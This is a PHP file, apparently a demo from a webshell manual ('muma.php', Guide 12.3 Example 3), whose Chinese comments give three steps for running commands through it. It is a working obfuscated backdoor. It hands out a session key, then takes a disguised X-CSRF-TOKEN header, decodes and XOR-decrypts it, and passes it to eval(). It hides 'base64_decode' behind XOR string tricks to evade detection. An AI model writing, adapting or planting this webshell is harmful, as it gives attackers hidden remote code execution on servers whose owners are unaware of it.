<?php
// Demo for Guide 12.3 Example 3 (muma.php) | 手册 12.3 样例三（异或+编解码+密钥协商）
// 使用三步（详见手册 12.3.1 ~ 12.3.3）：
// 1. GET 请求带任意 Token 头，获取返回的 Token 和 Cookie
// 2. 用 decode.php 计算 X-CSRF-TOKEN
// 3. POST 携带 Cookie 和 X-CSRF-TOKEN 头执行命令
session_start();

function set_token($v,$t) {
	$r="";
	for ($x=0; $x<strlen($v);$x++) {
		if(($x+1)%strlen($t)!=0) {
			$r.=chr(ord(substr($v,$x,$x+1))^ord(substr($t,$x%strlen($t),($x+1) % strlen($t))));
		} else {
			$r.=chr(ord(substr($v,$x,$x+1))^ord(substr($t,$x%strlen($t),16)));
		}
	}
	return $r;
}

if (isset($_SERVER["HTTP_TOKEN"])) {
	$t=substr(md5(rand()),16);
	$_SESSION['token']=$t;
	header('Token:'.$_SESSION['token']);
} else {
	if(!isset($_SESSION['token'])) {
		return;
	}
	$v=$_SERVER['HTTP_X_CSRF_TOKEN'];
	$b='DQHNGW'^'&0;+qc';
	$b.= '_dec'.chr(111).'de';
	$v=$b($v."");
	
	class E {
		public function __construct($p) {
			$c=('ZSLQWR'^'82?4af')."_d"."eco".chr(108-8)."e";
			$e = $c($p);
			eval(null.$e."");
		}
	}
	@new E(set_token($v, $_SESSION['token']));
}
